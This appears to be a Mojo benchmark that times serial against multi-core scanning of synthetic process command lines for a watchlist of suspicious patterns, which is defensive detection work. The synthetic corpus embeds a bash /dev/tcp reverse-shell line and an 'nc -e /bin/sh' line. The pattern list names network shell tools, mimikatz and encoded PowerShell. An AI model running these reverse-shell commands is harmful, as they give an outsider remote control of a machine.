"""Benchmark: serial vs multi-core watchlist scan.

Builds a large synthetic corpus of process command lines and scans it both
ways, reporting wall-clock and speedup. Demonstrates that algorithm.parallelize
spreads the per-text SIMD scans across the runtime's worker threads."""

from std.time import perf_counter_ns
from std.runtime.asyncrt import parallelism_level
from watchlist import WatchPattern, scan_texts, scan_texts_parallel


def build_corpus(n: Int) -> List[String]:
    """n command lines, padded to ~200 chars; ~2% carry a watchlist pattern."""
    var pad = String("")
    for _ in range(12):
        pad += String("/opt/app/bin/worker --flag=value ")  # ~33 chars each
    var texts = List[String]()
    for i in range(n):
        if i % 50 == 0:
            texts.append(String("/bin/bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1' ") + pad)
        elif i % 137 == 0:
            texts.append(String("/usr/bin/nc -e /bin/sh attacker ") + pad)
        else:
            texts.append(String("/usr/lib/systemd/systemd --user proc") + String(i) + String(" ") + pad)
    return texts^


def default_patterns() -> List[WatchPattern]:
    var p = List[WatchPattern]()
    p.append(WatchPattern(String("nc -e"), String("high")))
    p.append(WatchPattern(String("/dev/tcp/"), String("high")))
    p.append(WatchPattern(String("mimikatz"), String("critical")))
    p.append(WatchPattern(String("base64 -d"), String("medium")))
    p.append(WatchPattern(String("/tmp/.X11-unix"), String("medium")))
    p.append(WatchPattern(String("powershell -enc"), String("high")))
    p.append(WatchPattern(String("wget http"), String("low")))
    p.append(WatchPattern(String("chmod +s"), String("medium")))
    return p^


def main() raises:
    var n = 40000
    var pats = default_patterns()
    var texts = build_corpus(n)
    print("corpus:", n, "texts x", len(pats), "patterns | workers available:", parallelism_level())

    var t0 = perf_counter_ns()
    var serial = scan_texts(pats, texts)
    var t1 = perf_counter_ns()
    var par = scan_texts_parallel(pats, texts)
    var t2 = perf_counter_ns()

    var ser_ms = Float64(t1 - t0) / 1.0e6
    var par_ms = Float64(t2 - t1) / 1.0e6
    print("serial  :", ser_ms, "ms  ->", len(serial), "hits")
    print("parallel:", par_ms, "ms  ->", len(par), "hits")
    if par_ms > 0.0:
        print("speedup :", ser_ms / par_ms, "x")
    if len(serial) != len(par):
        print("[FAIL] hit counts differ")
    else:
        print("[ok] hit counts match")
